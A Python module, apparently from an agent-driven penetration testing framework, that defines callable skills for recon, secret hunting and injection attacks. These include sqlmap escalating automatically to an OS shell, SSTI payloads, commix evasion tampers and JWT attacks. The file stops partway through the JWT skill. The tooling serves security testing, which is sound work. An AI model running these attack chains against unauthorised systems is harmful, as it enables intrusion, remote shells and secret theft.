"""
VEXT Skills System v100 — Reusable, composable agent capabilities.

Skills are multi-step security testing procedures that agents invoke by name.
Each skill encapsulates a complete procedure (e.g., "scan_for_sqli" runs
parameter discovery, sqlmap with tuned flags, and escalation to os-shell)
into a single callable unit.

Design:
  - Skills are async functions with metadata (name, category, tools needed).
  - Skills compose: a chain skill can call recon + injection + browser skills.
  - Skills are discoverable: agents list available skills in their CIPHER prompt.
  - Skills are extensible: drop a new skill function + decorator and it's live.
  - All tool calls go through the executor (LocalExecutor or compatible).
  - Errors in one step degrade gracefully — the skill returns partial results.
  - Technique graph integration for full auditability.

Categories:
  recon      — reconnaissance and asset discovery
  injection  — parameter injection testing (SQLi, XSS, SSTI, CMDi)
  auth       — authentication / authorization testing
  cloud      — cloud-specific exploitation (AWS, GCP, K8s)
  chain      — multi-vulnerability chaining for higher impact
  defensive  — detection rule generation, compliance mapping

All network/tool calls are async.  Errors in one step do not abort the skill —
the skill degrades gracefully and marks failed steps in the result.
"""
from __future__ import annotations

import asyncio
import json
import logging
import os
import time
from dataclasses import dataclass, field
from enum import Enum
from typing import Any, Callable, Dict, List, Optional, Tuple

logger = logging.getLogger(__name__)


# ---------------------------------------------------------------------------
# Data structures
# ---------------------------------------------------------------------------

class SkillStatus(str, Enum):
    PENDING   = "pending"
    RUNNING   = "running"
    COMPLETED = "completed"
    PARTIAL   = "partial"   # some steps failed but skill produced results
    FAILED    = "failed"


@dataclass
class SkillStepResult:
    """Result from a single skill step."""
    step_name: str
    tool_id: str
    success: bool
    duration_s: float
    stdout: str = ""
    stderr: str = ""
    findings: List[Dict[str, Any]] = field(default_factory=list)
    discoveries: List[Dict[str, Any]] = field(default_factory=list)
    context_out: Dict[str, Any] = field(default_factory=dict)
    error: Optional[str] = None


@dataclass
class SkillResult:
    """Consolidated result from a full skill execution."""
    skill_name: str
    target: str
    status: SkillStatus
    steps: List[SkillStepResult] = field(default_factory=list)
    findings: List[Dict[str, Any]] = field(default_factory=list)
    discoveries: List[Dict[str, Any]] = field(default_factory=list)
    total_duration_s: float = 0.0
    suggested_skills: List[str] = field(default_factory=list)
    context: Dict[str, Any] = field(default_factory=dict)
    summary: str = ""

    def merge_step(self, step: SkillStepResult) -> None:
        self.steps.append(step)
        self.findings.extend(step.findings)
        self.discoveries.extend(step.discoveries)


@dataclass
class SkillMeta:
    """Lightweight metadata for deferred skill loading (no execute function)."""
    name: str
    description: str
    category: str
    required_tools: List[str]
    estimated_duration_sec: int
    tags: List[str] = field(default_factory=list)
    composable: bool = True
    # Module path for lazy loading — set by register_deferred()
    module_path: str = ""
    function_name: str = ""


@dataclass
class Skill:
    """Metadata and callable for a registered skill."""
    name: str
    description: str
    category: str   # "recon", "injection", "auth", "cloud", "chain", "defensive"
    required_tools: List[str]
    estimated_duration_sec: int
    execute: Callable  # async (target, params, context) -> SkillResult
    tags: List[str] = field(default_factory=list)
    composable: bool = True  # Can this skill be invoked by other skills?


# ---------------------------------------------------------------------------
# SkillRegistry — central registry with decorator-based registration
# ---------------------------------------------------------------------------

class SkillRegistry:
    """
    Maintains a registry of all available skills with lazy loading.

    Skills are registered in two modes:

    1. **Eager** (decorator ``@skill()`` or ``register()``): The execute
       function is available immediately. Used for skills defined in this module.

    2. **Deferred** (``register_deferred()``): Only metadata is stored at
       init time. The actual execute function is loaded via
       ``importlib.import_module()`` on first invocation, then cached.
       This speeds up agent startup by avoiding 120+ module imports.

    At agent startup, ``load_all()`` is called to populate the registry
    with built-in skills.
    """

    def __init__(self):
        self._skills: Dict[str, Skill] = {}
        # Deferred skills: metadata only until first invocation
        self._deferred: Dict[str, SkillMeta] = {}
        # Cache of lazily loaded skills (promoted from _deferred to _skills)
        self._load_count: int = 0

    # -- Registration ------------------------------------------------------

    def register(self, skill: Skill) -> None:
        """Register a skill by name (eager — execute function available now)."""
        self._skills[skill.name] = skill
        # Remove from deferred if previously registered as deferred
        self._deferred.pop(skill.name, None)
        logger.debug("Registered skill: %s [%s]", skill.name, skill.category)

    def register_deferred(
        self,
        name: str,
        description: str,
        category: str,
        module_path: str,
        function_name: str,
        required_tools: Optional[List[str]] = None,
        estimated_duration_sec: int = 60,
        tags: Optional[List[str]] = None,
    ) -> None:
        """Register skill metadata only — the execute function is loaded lazily.

        Parameters
        ----------
        module_path : str
            Dotted module path, e.g. ``"apps.unified_agent.skills_cloud"``.
        function_name : str
            Name of the async function inside that module.
        """
        meta = SkillMeta(
            name=name,
            description=description,
            category=category,
            required_tools=required_tools or [],
            estimated_duration_sec=estimated_duration_sec,
            tags=tags or [],
            module_path=module_path,
            function_name=function_name,
        )
        self._deferred[name] = meta
        logger.debug("Registered deferred skill: %s [%s] from %s", name, category, module_path)

    def _resolve_deferred(self, name: str) -> Optional[Skill]:
        """Lazily load a deferred skill's execute function and promote to _skills."""
        meta = self._deferred.get(name)
        if meta is None:
            return None

        import importlib
        try:
            mod = importlib.import_module(meta.module_path)
            fn = getattr(mod, meta.function_name)
        except (ImportError, AttributeError) as exc:
            logger.warning(
                "Failed to lazy-load skill %s from %s.%s: %s",
                name, meta.module_path, meta.function_name, exc,
            )
            return None

        skill = Skill(
            name=meta.name,
            description=meta.description,
            category=meta.category,
            required_tools=meta.required_tools,
            estimated_duration_sec=meta.estimated_duration_sec,
            execute=fn,
            tags=meta.tags,
            composable=meta.composable,
        )
        self._skills[name] = skill
        del self._deferred[name]
        self._load_count += 1
        logger.info("Lazy-loaded skill %s (%d total lazy loads)", name, self._load_count)
        return skill

    def skill(
        self,
        name: str,
        description: str,
        category: str,
        required_tools: Optional[List[str]] = None,
        estimated_duration_sec: int = 60,
        tags: Optional[List[str]] = None,
    ) -> Callable:
        """Decorator to register an async function as a skill."""
        def decorator(fn: Callable) -> Callable:
            s = Skill(
                name=name,
                description=description,
                category=category,
                required_tools=required_tools or [],
                estimated_duration_sec=estimated_duration_sec,
                execute=fn,
                tags=tags or [],
            )
            self.register(s)
            return fn
        return decorator

    # -- Lookup ------------------------------------------------------------

    def get(self, name: str) -> Optional[Skill]:
        """Look up a skill by exact name. Lazy-loads deferred skills on first access."""
        skill = self._skills.get(name)
        if skill is not None:
            return skill
        # Try lazy resolution from deferred registry
        return self._resolve_deferred(name)

    def list_all(self) -> List[Skill]:
        """Return all eagerly-loaded skills (does NOT trigger lazy loading)."""
        return list(self._skills.values())

    def list_by_category(self, category: str) -> List[Skill]:
        """Return skills filtered by category (includes deferred metadata)."""
        results = [s for s in self._skills.values() if s.category == category]
        # Include deferred skills as Skill stubs for listing (no execute loaded)
        for meta in self._deferred.values():
            if meta.category == category:
                results.append(Skill(
                    name=meta.name, description=meta.description,
                    category=meta.category, required_tools=meta.required_tools,
                    estimated_duration_sec=meta.estimated_duration_sec,
                    execute=lambda *a, **kw: None,  # placeholder
                    tags=meta.tags, composable=meta.composable,
                ))
        return results

    def list_names(self) -> List[str]:
        """Return all registered skill names (eager + deferred)."""
        return list(self._skills.keys()) + list(self._deferred.keys())

    def search(self, query: str) -> List[Skill]:
        """Fuzzy search skills by name, description, or tags (eager only)."""
        q = query.lower()
        results = []
        for s in self._skills.values():
            if (
                q in s.name.lower()
                or q in s.description.lower()
                or any(q in t.lower() for t in s.tags)
            ):
                results.append(s)
        return results

    def format_for_prompt(self, max_skills: int = 30) -> str:
        """Format skill list for injection into CIPHER/7B prompt.

        Uses metadata from both eager and deferred skills so all skills
        appear in the prompt without triggering lazy imports.
        """
        lines = ["AVAILABLE SKILLS (invoke by name):"]
        count = 0
        # Eager skills first
        for s in self._skills.values():
            if count >= max_skills:
                break
            tools_str = ", ".join(s.required_tools[:4])
            if len(s.required_tools) > 4:
                tools_str += f" +{len(s.required_tools) - 4} more"
            lines.append(
                f"  - {s.name} [{s.category}] — {s.description} "
                f"(tools: {tools_str}, ~{s.estimated_duration_sec}s)"
            )
            count += 1
        # Deferred skills (metadata only — no import triggered)
        for meta in self._deferred.values():
            if count >= max_skills:
                break
            tools_str = ", ".join(meta.required_tools[:4])
            if len(meta.required_tools) > 4:
                tools_str += f" +{len(meta.required_tools) - 4} more"
            lines.append(
                f"  - {meta.name} [{meta.category}] — {meta.description} "
                f"(tools: {tools_str}, ~{meta.estimated_duration_sec}s)"
            )
            count += 1
        return "\n".join(lines)

    def action_vocab_entries(self) -> List[str]:
        """Return skill.* entries for ACTION_VOCAB integration (eager + deferred)."""
        entries = [f"skill.{s.name}" for s in self._skills.values()]
        entries.extend(f"skill.{name}" for name in self._deferred)
        return entries


# ---------------------------------------------------------------------------
# Global registry instance — skills register against this
# ---------------------------------------------------------------------------

_registry = SkillRegistry()


def get_registry() -> SkillRegistry:
    """Return the global skill registry."""
    return _registry


# ---------------------------------------------------------------------------
# Executor helper — runs a tool and returns a SkillStepResult
# ---------------------------------------------------------------------------

async def _run_tool(
    executor,
    tool_id: str,
    params: Dict[str, Any],
    step_name: str,
    technique_graph=None,
    agent_id: str = "",
    timeout_s: float = 120.0,
) -> SkillStepResult:
    """Run a single tool via the executor, returning a SkillStepResult."""
    t0 = time.monotonic()
    try:
        if executor is None:
            raise RuntimeError("no executor configured")

        raw = await asyncio.wait_for(
            asyncio.get_event_loop().run_in_executor(
                None,
                lambda: executor.run_tool(tool_id, params),
            ),
            timeout=timeout_s,
        )

        stdout = raw.get("stdout", "") if isinstance(raw, dict) else str(raw)
        stderr = raw.get("stderr", "") if isinstance(raw, dict) else ""
        success = raw.get("success", True) if isinstance(raw, dict) else True

        sr = SkillStepResult(
            step_name=step_name,
            tool_id=tool_id,
            success=success,
            duration_s=time.monotonic() - t0,
            stdout=stdout[:8192],
            stderr=stderr[:2048],
        )
    except asyncio.TimeoutError:
        sr = SkillStepResult(
            step_name=step_name,
            tool_id=tool_id,
            success=False,
            duration_s=time.monotonic() - t0,
            error=f"Timed out after {timeout_s}s",
        )
    except Exception as exc:
        sr = SkillStepResult(
            step_name=step_name,
            tool_id=tool_id,
            success=False,
            duration_s=time.monotonic() - t0,
            error=str(exc)[:512],
        )

    if technique_graph:
        try:
            technique_graph.record_attempt(
                action_type="skill",
                command_id=f"skill.{step_name}",
                target_endpoint=params.get("target", params.get("url", "")),
                params={"tool": tool_id, "step": step_name},
                success=sr.success,
                agent_id=agent_id,
            )
        except Exception:
            pass

    return sr


def _finalize_result(result: SkillResult) -> SkillResult:
    """Set final status based on step outcomes."""
    failed = sum(1 for s in result.steps if not s.success)
    if failed == 0:
        result.status = SkillStatus.COMPLETED
    elif result.findings:
        result.status = SkillStatus.PARTIAL
    elif all(not s.success for s in result.steps):
        result.status = SkillStatus.FAILED
    else:
        result.status = SkillStatus.PARTIAL
    return result


def _extract_injection_findings(
    tool_id: str, stdout: str, target: str, param: str = "",
) -> List[Dict[str, Any]]:
    """Common injection finding extraction used by multiple skills."""
    findings = []
    signals = [
        "parameter is vulnerable",
        "injection point",
        "command injection",
        "template injection",
        "[+]",
        "injectable",
    ]
    for sig in signals:
        if sig.lower() in stdout.lower():
            findings.append({
                "source": tool_id,
                "type": "injection",
                "signal": sig,
                "target": target,
                "param": param,
            })
            break
    return findings


def _extract_nuclei_findings(stdout: str) -> List[Dict[str, Any]]:
    """Extract findings from nuclei output."""
    findings = []
    for line in stdout.splitlines():
        low = line.lower()
        if "[critical]" in low or "[high]" in low or "[medium]" in low:
            findings.append({"source": "nuclei", "raw": line.strip()})
    return findings


# =========================================================================
# RECON SKILLS
# =========================================================================

@_registry.skill(
    name="full_recon",
    description="Complete recon chain: subfinder -> dnsx -> naabu -> httpx -> katana",
    category="recon",
    required_tools=["recon.subfinder", "recon.dnsx", "scan.naabu", "enum.httpx", "recon.katana"],
    estimated_duration_sec=300,
    tags=["recon", "subdomain", "port", "crawl"],
)
async def full_recon(target: str, params: Dict[str, Any], context: Dict[str, Any]) -> SkillResult:
    """Run full recon pipeline: subdomain enum -> DNS resolve -> port scan -> HTTP probe -> crawl."""
    executor = context.get("executor")
    tgraph = context.get("technique_graph")
    agent_id = context.get("agent_id", "")
    result = SkillResult(skill_name="full_recon", target=target, status=SkillStatus.RUNNING)
    t0 = time.monotonic()

    # Step 1: Subdomain enumeration
    sr1 = await _run_tool(executor, "recon.subfinder", {"target": target, "timeout": 120},
                          "subfinder", tgraph, agent_id)
    result.merge_step(sr1)
    subdomains = [l.strip() for l in sr1.stdout.splitlines() if l.strip()] if sr1.success else [target]

    # Step 2: DNS resolution
    sr2 = await _run_tool(executor, "recon.dnsx", {"hosts": subdomains, "resolve": True},
                          "dnsx", tgraph, agent_id)
    result.merge_step(sr2)
    live_hosts = [l.strip() for l in sr2.stdout.splitlines() if l.strip()] if sr2.success else subdomains

    # Step 3: Port scanning
    sr3 = await _run_tool(executor, "scan.naabu", {"hosts": live_hosts, "top_ports": 1000},
                          "naabu", tgraph, agent_id)
    result.merge_step(sr3)

    # Step 4: HTTP probing
    sr4 = await _run_tool(executor, "enum.httpx", {
        "targets": live_hosts, "follow_redirects": True,
        "title": True, "tech_detect": True, "status_code": True,
    }, "httpx", tgraph, agent_id)
    result.merge_step(sr4)
    live_http = [l.split()[0] for l in sr4.stdout.splitlines()
                 if l.startswith("http")] if sr4.success else [target]

    # Step 5: Web crawling
    sr5 = await _run_tool(executor, "recon.katana", {
        "targets": live_http[:20], "depth": 3, "js_crawl": True,
    }, "katana", tgraph, agent_id)
    result.merge_step(sr5)

    result.context = {
        "subdomains": subdomains,
        "live_hosts": live_hosts,
        "live_http": live_http,
    }
    result.suggested_skills = ["technology_fingerprint", "js_secret_hunt", "test_sqli_all_params"]
    result.total_duration_s = time.monotonic() - t0
    result.summary = (
        f"Discovered {len(subdomains)} subdomains, {len(live_hosts)} live hosts, "
        f"{len(live_http)} HTTP endpoints"
    )
    return _finalize_result(result)


@_registry.skill(
    name="subdomain_takeover_check",
    description="Find dangling CNAMEs and verify subdomain takeover potential",
    category="recon",
    required_tools=["recon.subfinder", "recon.dnsx"],
    estimated_duration_sec=180,
    tags=["recon", "subdomain", "takeover", "cname"],
)
async def subdomain_takeover_check(target: str, params: Dict[str, Any], context: Dict[str, Any]) -> SkillResult:
    """Enumerate subdomains, check CNAME records, verify takeover viability."""
    executor = context.get("executor")
    tgraph = context.get("technique_graph")
    agent_id = context.get("agent_id", "")
    result = SkillResult(skill_name="subdomain_takeover_check", target=target, status=SkillStatus.RUNNING)
    t0 = time.monotonic()

    # Step 1: Subdomain enumeration
    sr1 = await _run_tool(executor, "recon.subfinder", {"target": target, "timeout": 120},
                          "subfinder", tgraph, agent_id)
    result.merge_step(sr1)
    subdomains = [l.strip() for l in sr1.stdout.splitlines() if l.strip()] if sr1.success else [target]

    # Step 2: CNAME resolution for dangling checks
    sr2 = await _run_tool(executor, "recon.dnsx", {
        "hosts": subdomains, "cname": True, "resp": True,
    }, "dnsx_cname", tgraph, agent_id)
    result.merge_step(sr2)

    # Step 3: Check each CNAME for dangling service (NXDOMAIN on CNAME target)
    dangling_services = [
        "s3.amazonaws.com", "github.io", "herokuapp.com", "azurewebsites.net",
        "cloudfront.net", "elasticbeanstalk.com", "shopify.com",
        "zendesk.com", "readme.io", "surge.sh", "bitbucket.io",
        "ghost.io", "helpscoutdocs.com", "feedpress.me",
    ]
    dangling = []
    if sr2.success:
        for line in sr2.stdout.splitlines():
            for svc in dangling_services:
                if svc in line.lower():
                    dangling.append({"subdomain": line.split()[0], "cname_target": svc, "raw": line})

    # Step 4: Verify with HTTP probe on dangling candidates
    if dangling:
        dangling_hosts = [d["subdomain"] for d in dangling[:10]]
        sr3 = await _run_tool(executor, "enum.httpx", {
            "targets": dangling_hosts, "follow_redirects": False,
            "status_code": True,
        }, "httpx_verify", tgraph, agent_id)
        result.merge_step(sr3)

        # If response is 404/NXDOMAIN, it's likely takeover-able
        if sr3.success:
            for line in sr3.stdout.splitlines():
                if "404" in line or "NXDOMAIN" in line or "no such host" in line.lower():
                    host = line.split()[0] if line.split() else ""
                    result.findings.append({
                        "type": "subdomain_takeover",
                        "severity": "high",
                        "target": host,
                        "evidence": line.strip(),
                    })

    result.context = {"dangling_cnames": dangling, "subdomains": subdomains}
    result.total_duration_s = time.monotonic() - t0
    result.summary = f"Checked {len(subdomains)} subdomains, found {len(dangling)} dangling CNAMEs"
    return _finalize_result(result)


@_registry.skill(
    name="technology_fingerprint",
    description="Identify tech stack via HTTP probing and wappalyzer-style detection",
    category="recon",
    required_tools=["enum.httpx"],
    estimated_duration_sec=60,
    tags=["recon", "fingerprint", "tech_stack", "wappalyzer"],
)
async def technology_fingerprint(target: str, params: Dict[str, Any], context: Dict[str, Any]) -> SkillResult:
    """Fingerprint technology stack using httpx tech detection and header analysis."""
    executor = context.get("executor")
    tgraph = context.get("technique_graph")
    agent_id = context.get("agent_id", "")
    result = SkillResult(skill_name="technology_fingerprint", target=target, status=SkillStatus.RUNNING)
    t0 = time.monotonic()

    # Step 1: httpx with full tech detection
    sr1 = await _run_tool(executor, "enum.httpx", {
        "targets": [target], "follow_redirects": True,
        "title": True, "tech_detect": True, "status_code": True,
        "web_server": True, "content_type": True, "response_time": True,
        "hash": "sha256",
    }, "httpx_fingerprint", tgraph, agent_id)
    result.merge_step(sr1)

    # Step 2: Scan with nuclei tech-detect templates
    sr2 = await _run_tool(executor, "scan.nuclei", {
        "targets": [target], "tags": "tech",
        "severity": "info",
    }, "nuclei_tech", tgraph, agent_id)
    result.merge_step(sr2)

    # Parse tech detections from httpx output
    tech_stack: Dict[str, str] = {}
    if sr1.success:
        for line in sr1.stdout.splitlines():
            parts = line.split()
            if len(parts) >= 2:
                tech_stack[parts[0]] = " ".join(parts[1:])

    result.context = {"tech_stack": tech_stack}
    result.discoveries = [{"type": "tech_stack", "data": tech_stack}]
    result.total_duration_s = time.monotonic() - t0
    result.summary = f"Identified {len(tech_stack)} technology components"
    result.suggested_skills = ["test_sqli_all_params", "test_xss_reflected"]
    return _finalize_result(result)


@_registry.skill(
    name="js_secret_hunt",
    description="Crawl JS files and extract API keys, tokens, and hardcoded secrets",
    category="recon",
    required_tools=["recon.katana", "secret.secretfinder", "secret.trufflehog"],
    estimated_duration_sec=180,
    tags=["recon", "secrets", "javascript", "api_key"],
)
async def js_secret_hunt(target: str, params: Dict[str, Any], context: Dict[str, Any]) -> SkillResult:
    """Crawl JS files from target, then scan for hardcoded secrets and API keys."""
    executor = context.get("executor")
    tgraph = context.get("technique_graph")
    agent_id = context.get("agent_id", "")
    result = SkillResult(skill_name="js_secret_hunt", target=target, status=SkillStatus.RUNNING)
    t0 = time.monotonic()

    # Step 1: Crawl for JS files
    sr1 = await _run_tool(executor, "recon.katana", {
        "targets": [target], "depth": 3, "js_crawl": True,
        "extension_filter": "js",
    }, "katana_js", tgraph, agent_id)
    result.merge_step(sr1)
    js_urls = [l.strip() for l in sr1.stdout.splitlines()
               if l.strip().endswith(".js")] if sr1.success else []

    # Step 2: SecretFinder on discovered JS URLs
    if js_urls:
        sr2 = await _run_tool(executor, "secret.secretfinder", {
            "urls": js_urls[:50], "output_format": "json",
        }, "secretfinder", tgraph, agent_id)
        result.merge_step(sr2)

        # Parse secrets from output
        if sr2.success:
            for line in sr2.stdout.splitlines():
                low = line.lower()
                if any(k in low for k in ["api_key", "apikey", "secret", "token", "password", "aws_"]):
                    result.findings.append({
                        "type": "hardcoded_secret",
                        "severity": "high",
                        "source": "secretfinder",
                        "evidence": line.strip()[:512],
                    })

    # Step 3: TruffleHog for deeper secret scanning
    sr3 = await _run_tool(executor, "secret.trufflehog", {
        "target": target, "only_verified": True,
    }, "trufflehog", tgraph, agent_id)
    result.merge_step(sr3)
    if sr3.success:
        for line in sr3.stdout.splitlines():
            if "verified" in line.lower() or "found" in line.lower():
                result.findings.append({
                    "type": "verified_secret",
                    "severity": "critical",
                    "source": "trufflehog",
                    "evidence": line.strip()[:512],
                })

    result.context = {"js_urls": js_urls[:20]}
    result.total_duration_s = time.monotonic() - t0
    result.summary = f"Scanned {len(js_urls)} JS files, found {len(result.findings)} secrets"
    return _finalize_result(result)


# =========================================================================
# INJECTION SKILLS
# =========================================================================

@_registry.skill(
    name="test_sqli_all_params",
    description="Discover all parameters and test each for SQL injection with sqlmap escalation",
    category="injection",
    required_tools=["enum.arjun", "inject.sqlmap"],
    estimated_duration_sec=300,
    tags=["injection", "sqli", "sqlmap", "params"],
)
async def test_sqli_all_params(target: str, params: Dict[str, Any], context: Dict[str, Any]) -> SkillResult:
    """Discover parameters via arjun, then test each with sqlmap. Escalate to os-shell if injectable."""
    executor = context.get("executor")
    tgraph = context.get("technique_graph")
    agent_id = context.get("agent_id", "")
    result = SkillResult(skill_name="test_sqli_all_params", target=target, status=SkillStatus.RUNNING)
    t0 = time.monotonic()

    # Step 1: Parameter discovery
    sr1 = await _run_tool(executor, "enum.arjun", {
        "url": target, "method": "GET,POST", "stable": True,
    }, "arjun_params", tgraph, agent_id)
    result.merge_step(sr1)

    # Parse discovered params
    discovered_params = params.get("params_list", [])
    if sr1.success and not discovered_params:
        for line in sr1.stdout.splitlines():
            stripped = line.strip()
            if stripped and not stripped.startswith("[") and not stripped.startswith("#"):
                discovered_params.append(stripped)
    if not discovered_params:
        discovered_params = ["id", "q", "search", "page", "user", "name", "email"]

    # Step 2: Test each param with sqlmap
    injectable_params = []
    for p in discovered_params[:15]:
        sep = "&" if "?" in target else "?"
        test_url = f"{target}{sep}{p}=1"
        sr = await _run_tool(executor, "inject.sqlmap", {
            "url": test_url,
            "param": p,
            "level": 3,
            "risk": 2,
            "technique": "BEUST",
            "batch": True,
            "dump": False,
        }, f"sqlmap_{p}", tgraph, agent_id, timeout_s=120.0)
        result.merge_step(sr)

        findings = _extract_injection_findings("inject.sqlmap", sr.stdout, target, p)
        if findings:
            injectable_params.append(p)
            result.findings.extend(findings)

    # Step 3: Escalation — if any injectable, try os-shell on the first one
    if injectable_params:
        escalation_param = injectable_params[0]
        sep = "&" if "?" in target else "?"
        sr_esc = await _run_tool(executor, "inject.sqlmap", {
            "url": f"{target}{sep}{escalation_param}=1",
            "param": escalation_param,
            "flags": "--os-shell",
            "batch": True,
        }, "sqlmap_escalate", tgraph, agent_id, timeout_s=180.0)
        result.merge_step(sr_esc)
        if sr_esc.success and "os-shell" in sr_esc.stdout.lower():
            result.findings.append({
                "type": "os_shell_via_sqli",
                "severity": "critical",
                "target": target,
                "param": escalation_param,
            })

    result.context = {"injectable_params": injectable_params, "discovered_params": discovered_params}
    result.total_duration_s = time.monotonic() - t0
    result.summary = f"Tested {len(discovered_params)} params, {len(injectable_params)} injectable"
    result.suggested_skills = ["chain_ssrf_to_rce"] if injectable_params else []
    return _finalize_result(result)


@_registry.skill(
    name="test_xss_reflected",
    description="Crawl forms and test each for reflected XSS with dalfox, verify in browser",
    category="injection",
    required_tools=["recon.katana", "xss.dalfox"],
    estimated_duration_sec=240,
    tags=["injection", "xss", "reflected", "dalfox", "browser"],
)
async def test_xss_reflected(target: str, params: Dict[str, Any], context: Dict[str, Any]) -> SkillResult:
    """Crawl target for forms/params, then test with dalfox for reflected XSS."""
    executor = context.get("executor")
    tgraph = context.get("technique_graph")
    agent_id = context.get("agent_id", "")
    result = SkillResult(skill_name="test_xss_reflected", target=target, status=SkillStatus.RUNNING)
    t0 = time.monotonic()

    # Step 1: Crawl for endpoints with params
    sr1 = await _run_tool(executor, "recon.katana", {
        "targets": [target], "depth": 3, "form_extract": True,
    }, "katana_forms", tgraph, agent_id)
    result.merge_step(sr1)

    urls_with_params = []
    if sr1.success:
        for line in sr1.stdout.splitlines():
            if "?" in line or "form" in line.lower():
                urls_with_params.append(line.strip())
    if not urls_with_params:
        urls_with_params = [target]

    # Step 2: Dalfox on each URL
    xss_found = []
    for url in urls_with_params[:20]:
        sr = await _run_tool(executor, "xss.dalfox", {
            "url": url,
            "mining_dict": True,
            "deep_domxss": True,
            "follow_redirects": True,
        }, f"dalfox_{len(result.steps)}", tgraph, agent_id, timeout_s=90.0)
        result.merge_step(sr)

        if sr.success:
            for line in sr.stdout.splitlines():
                low = line.lower()
                if "verified" in low or "[poc]" in low or "[vuln]" in low:
                    xss_found.append({"url": url, "evidence": line.strip()})
                    result.findings.append({
                        "type": "reflected_xss",
                        "severity": "high",
                        "target": url,
                        "source": "dalfox",
                        "evidence": line.strip()[:512],
                    })

    result.context = {"xss_endpoints": xss_found, "crawled_urls": len(urls_with_params)}
    result.total_duration_s = time.monotonic() - t0
    result.summary = f"Tested {len(urls_with_params)} endpoints, found {len(xss_found)} XSS"
    result.suggested_skills = ["chain_xss_to_ato"] if xss_found else []
    return _finalize_result(result)


@_registry.skill(
    name="test_ssti",
    description="Detect template engine and inject template syntax for SSTI -> RCE",
    category="injection",
    required_tools=["enum.arjun", "inject.tplmap"],
    estimated_duration_sec=180,
    tags=["injection", "ssti", "template", "rce"],
)
async def test_ssti(target: str, params: Dict[str, Any], context: Dict[str, Any]) -> SkillResult:
    """Detect template engine, inject template syntax, escalate to RCE."""
    executor = context.get("executor")
    tgraph = context.get("technique_graph")
    agent_id = context.get("agent_id", "")
    result = SkillResult(skill_name="test_ssti", target=target, status=SkillStatus.RUNNING)
    t0 = time.monotonic()

    # Step 1: Discover params
    sr1 = await _run_tool(executor, "enum.arjun", {
        "url": target, "method": "GET,POST", "stable": True,
    }, "arjun_params", tgraph, agent_id)
    result.merge_step(sr1)

    discovered_params = []
    if sr1.success:
        for line in sr1.stdout.splitlines():
            stripped = line.strip()
            if stripped and not stripped.startswith("["):
                discovered_params.append(stripped)
    if not discovered_params:
        discovered_params = ["name", "template", "page", "view", "msg", "text", "input"]

    # Step 2: SSTI probes — mathematical expression test
    ssti_payloads = [
        ("{{7*7}}", "49"),           # Jinja2, Twig
        ("${7*7}", "49"),             # FreeMarker, Velocity
        ("#{7*7}", "49"),             # Thymeleaf, Ruby ERB
        ("<%= 7*7 %>", "49"),         # ERB, EJS
        ("{{7*'7'}}", "7777777"),     # Jinja2 string multiplication
    ]

    vulnerable_params = []
    for p in discovered_params[:10]:
        for payload, expected in ssti_payloads:
            sep = "&" if "?" in target else "?"
            test_url = f"{target}{sep}{p}={payload}"
            sr = await _run_tool(executor, "enum.httpx", {
                "targets": [test_url], "body_preview": 500,
            }, f"ssti_probe_{p}", tgraph, agent_id, timeout_s=30.0)
            result.merge_step(sr)

            if sr.success and expected in sr.stdout:
                vulnerable_params.append({"param": p, "payload": payload, "engine_hint": payload[:3]})
                result.findings.append({
                    "type": "ssti",
                    "severity": "critical",
                    "target": target,
                    "param": p,
                    "payload": payload,
                    "evidence": f"Response contained {expected} from {payload}",
                })
                break  # Found for this param, move to next

    # Step 3: Tplmap for full exploitation on vulnerable params
    for vp in vulnerable_params[:3]:
        sr = await _run_tool(executor, "inject.tplmap", {
            "url": target, "param": vp["param"],
        }, f"tplmap_{vp['param']}", tgraph, agent_id, timeout_s=120.0)
        result.merge_step(sr)

    result.context = {"vulnerable_params": vulnerable_params}
    result.total_duration_s = time.monotonic() - t0
    result.summary = f"Tested {len(discovered_params)} params for SSTI, {len(vulnerable_params)} vulnerable"
    return _finalize_result(result)


@_registry.skill(
    name="test_command_injection",
    description="Test for command injection with commix using multiple encodings",
    category="injection",
    required_tools=["inject.commix"],
    estimated_duration_sec=180,
    tags=["injection", "cmdi", "commix", "rce"],
)
async def test_command_injection(target: str, params: Dict[str, Any], context: Dict[str, Any]) -> SkillResult:
    """Test for OS command injection with commix, trying multiple encoding/evasion techniques."""
    executor = context.get("executor")
    tgraph = context.get("technique_graph")
    agent_id = context.get("agent_id", "")
    result = SkillResult(skill_name="test_command_injection", target=target, status=SkillStatus.RUNNING)
    t0 = time.monotonic()

    test_params = params.get("params_list", [])
    if not test_params:
        test_params = ["cmd", "exec", "command", "ping", "query", "ip", "host", "file", "path"]

    tamper_techniques = [
        "",                         # No tamper
        "base64encode",             # Base64
        "hexencode",                # Hex encoding
        "doublequoting",            # Double-quoting evasion
    ]

    injectable = []
    for p in test_params[:10]:
        for tamper in tamper_techniques:
            sep = "&" if "?" in target else "?"
            test_url = f"{target}{sep}{p}=test"
            sr = await _run_tool(executor, "inject.commix", {
                "url": test_url,
                "param": p,
                "level": 3,
                "os_cmd": "id",
                "tamper": tamper,
            }, f"commix_{p}_{tamper or 'none'}", tgraph, agent_id, timeout_s=90.0)
            result.merge_step(sr)

            findings = _extract_injection_findings("inject.commix", sr.stdout, target, p)
            if findings:
                injectable.append({"param": p, "tamper": tamper})
                result.findings.extend(findings)
                break  # Found for this param, skip other tampers

    result.context = {"injectable_params": injectable}
    result.total_duration_s = time.monotonic() - t0
    result.summary = f"Tested {len(test_params)} params with {len(tamper_techniques)} tampers, {len(injectable)} injectable"
    return _finalize_result(result)


# =========================================================================
# AUTH SKILLS
# =========================================================================

@_registry.skill(
    name="test_jwt_security",
    description="Extract JWT, test none algorithm, key confusion, expiry bypass",
    category="auth",
    required_tools=["auth.jwt_tool"],
    estimated_duration_sec=120,
    tags=["auth", "jwt", "none_alg", "key_confusion"],
)
async def test_jwt_security(target: str, params: Dict[str, Any], context: Dict[str, Any]) -> SkillResult:
    """Extract JWT from target, then test for none algorithm, key confusion, and expiry issues."""
    executor = context.get("executor")
    tgraph = context.get("technique_graph")
    agent_id = context.get("agent_id", "")
    result = SkillResult(skill_name="test_jwt_security", target=target, status=SkillStatus.RUNNING)
    t0 = time.monotonic()

    jwt_token = params.get("token", "")

    # Step 1: If no token provided, try to extract from headers/cookies
    if not jwt_token:
        sr1 = await _run_tool(executor, "enum.httpx", {
            "targets": [target], "include_response_header": True, "include_cookies": True,
        }, "extract_jwt", tgraph, agent_id)
        result.merge_step(sr1)
        if sr1.success:
            for line in sr1.stdout.splitlines():
                if "eyJ" in line:  # JWT base64 header prefix
                    parts = line.split()
                    for part in parts:
                        if part.startswith("eyJ") and part.count(".") == 2:
                            jwt_token = part
                            break
